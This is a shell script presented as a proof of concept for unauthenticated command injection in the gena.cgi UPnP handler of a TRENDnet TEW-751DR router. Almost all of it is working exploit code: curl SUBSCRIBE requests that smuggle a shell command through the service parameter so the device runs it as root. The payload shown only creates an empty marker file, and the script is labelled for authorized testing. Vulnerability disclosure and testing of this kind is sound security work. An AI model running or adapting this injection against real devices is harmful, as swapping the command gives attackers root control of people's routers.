#!/bin/sh
# Non-destructive PoC — Unauthenticated OS command injection in gena.cgi
# Target: TRENDnet TEW-751DR v1.03B03 (UPnP on LAN, TCP 49152, factory default)
#
# Usage: sh poc.sh <router_lan_ip>
# Effect: creates an EMPTY file /tmp/GENA_POC_MARK on the device, owned by root.
# It changes no configuration and survives nothing (volatile tmpfs).
# Verify: through any independent channel (e.g. telnet/serial/another shell)
# run: ls -l /tmp/GENA_POC_MARK
#
# For authorized testing only.

TARGET="${1:?usage: $0 <host>}"
MARKER="GENA_POC_MARK"

echo "[*] Sending crafted SUBSCRIBE to http://$TARGET:49152/gena.cgi"
curl -g -sS --max-time 10 -X SUBSCRIBE \
 "http://$TARGET:49152/gena.cgi?service=POC;touch\${IFS}/tmp/$MARKER;" \
 -H 'NT: upnp:event' \
 -H 'TIMEOUT: Second-600' \
 -H 'CALLBACK: <http://<callback-host>:8080/x>'

echo
echo "[*] If the response was '200 OK' with a SID, the timer job is queued."
echo "[*] Within ~1s the device executes: touch /tmp/$MARKER (as root)"
echo "[*] Verify on the device: ls -l /tmp/$MARKER"
echo
echo "[*] Control (URL-encoded payload — accepted but NOT executed,"
echo " proving mathopd does not decode REQUEST_URI):"
curl -g -sS --max-time 10 -X SUBSCRIBE \
 "http://$TARGET:49152/gena.cgi?service=POC2%3btouch\${IFS}/tmp/${MARKER}_NOPE%3b%23" \
 -H 'NT: upnp:event' \
 -H 'TIMEOUT: Second-600' \
 -H 'CALLBACK: <http://<callback-host>:8080/x>'
echo
echo "[*] /tmp/${MARKER}_NOPE must NOT exist on the device."
